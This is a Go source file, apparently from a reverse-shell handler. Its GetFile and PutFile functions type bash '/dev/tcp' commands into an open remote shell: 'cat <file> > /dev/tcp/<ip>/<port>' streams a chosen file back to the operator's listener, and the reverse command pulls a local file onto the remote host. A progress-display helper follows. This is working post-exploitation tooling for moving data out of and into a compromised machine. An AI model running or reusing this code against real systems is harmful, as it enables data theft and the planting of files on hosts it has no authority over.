package transfer

import (
	"fmt"
	"io"
	"net"
	"os"
	"path/filepath"
	"time"
)

func GetFile(remoteFile string, conn net.Conn) {
	if localIP == "" {
		fmt.Fprintf(os.Stderr, "\r\n[WARNING] No IP configured\r\n")
		return
	}

	ln, err := net.Listen("tcp", fmt.Sprintf("%s:0", localIP))
	if err != nil {
		fmt.Fprintf(os.Stderr, "\r\n[WARNING] Error: %v\r\n", err)
		return
	}
	defer ln.Close()

	port := ln.Addr().(*net.TCPAddr).Port
	localFile := filepath.Base(remoteFile)

	cmd := fmt.Sprintf("cat %s > /dev/tcp/%s/%d\n", remoteFile, localIP, port)
	conn.Write([]byte(cmd))

	fmt.Fprintf(os.Stderr, "\r\n[INFO] Downloading %s...\r\n", remoteFile)

	ln.(*net.TCPListener).SetDeadline(time.Now().Add(30 * time.Second))
	tempConn, err := ln.Accept()
	if err != nil {
		fmt.Fprintf(os.Stderr, "\r\n[WARNING] Timeout\r\n")
		return
	}
	defer tempConn.Close()

	file, _ := os.Create(localFile)
	defer file.Close()

	written := copyWithProgress(file, tempConn, 0, "Downloading")
	fmt.Fprintf(os.Stderr, "\r\n[SUCCESS] Downloaded: %s (%d bytes)\r\n\r\n", localFile, written)
}

func PutFile(localFile string, conn net.Conn) {
	if localIP == "" {
		fmt.Fprintf(os.Stderr, "\r\n[WARNING] No IP configured\r\n")
		return
	}

	file, err := os.Open(localFile)
	if err != nil {
		fmt.Fprintf(os.Stderr, "\r\n[WARNING] Error opening file: %v\r\n", err)
		return
	}
	defer file.Close()

	stat, err := file.Stat()
	if err != nil {
		return
	}

	ln, err := net.Listen("tcp", fmt.Sprintf("%s:0", localIP))
	if err != nil {
		fmt.Fprintf(os.Stderr, "\r\n[WARNING] Error: %v\r\n", err)
		return
	}
	defer ln.Close()

	port := ln.Addr().(*net.TCPAddr).Port
	remoteFile := filepath.Base(localFile)

	cmd := fmt.Sprintf("cat < /dev/tcp/%s/%d > %s\n", localIP, port, remoteFile)
	conn.Write([]byte(cmd))

	fmt.Fprintf(os.Stderr, "\r\n[INFO] Uploading %s (%d bytes)...\r\n", localFile, stat.Size())

	ln.(*net.TCPListener).SetDeadline(time.Now().Add(5 * time.Second))
	tempConn, err := ln.Accept()
	if err != nil {
		fmt.Fprintf(os.Stderr, "\r\n[WARNING] Remote host didn't connect back\r\n")
		return
	}
	defer tempConn.Close()

	written := copyWithProgress(tempConn, file, stat.Size(), "Uploading")

	if tcpConn, ok := tempConn.(*net.TCPConn); ok {
		tcpConn.CloseWrite()
	}

	fmt.Fprintf(os.Stderr, "\r\n[SUCCESS] Uploaded: %s (%d bytes)\r\n\r\n", remoteFile, written)
}

func copyWithProgress(dst io.Writer, src io.Reader, total int64, label string) int64 {
	buf := make([]byte, 32*1024)
	var written int64
	lastUpdate := time.Now()

	for {
		n, err := src.Read(buf)
		if n > 0 {
			dst.Write(buf[:n])
			written += int64(n)

			if time.Since(lastUpdate) > 100*time.Millisecond {
				if total > 0 {
					pct := float64(written) / float64(total) * 100
					fmt.Fprintf(os.Stderr, "\r[INFO] %s: %.0f%% (%s/%s)",
						label, pct, formatSize(written), formatSize(total))
				} else {
					fmt.Fprintf(os.Stderr, "\r[INFO] %s: %s", label, formatSize(written))
				}
				lastUpdate = time.Now()
			}
		}
		if err != nil {
			break
		}
	}
	fmt.Fprintf(os.Stderr, "\r\x1b[K")
	return written
}

func formatSize(bytes int64) string {
	const unit = 1024
	if bytes < unit {
		return fmt.Sprintf("%d B", bytes)
	}
	div, exp := int64(unit), 0
	for n := bytes / unit; n >= unit; n /= unit {
		div *= unit
		exp++
	}
	return fmt.Sprintf("%.1f %cB", float64(bytes)/float64(div), "KMGTPE"[exp])
}
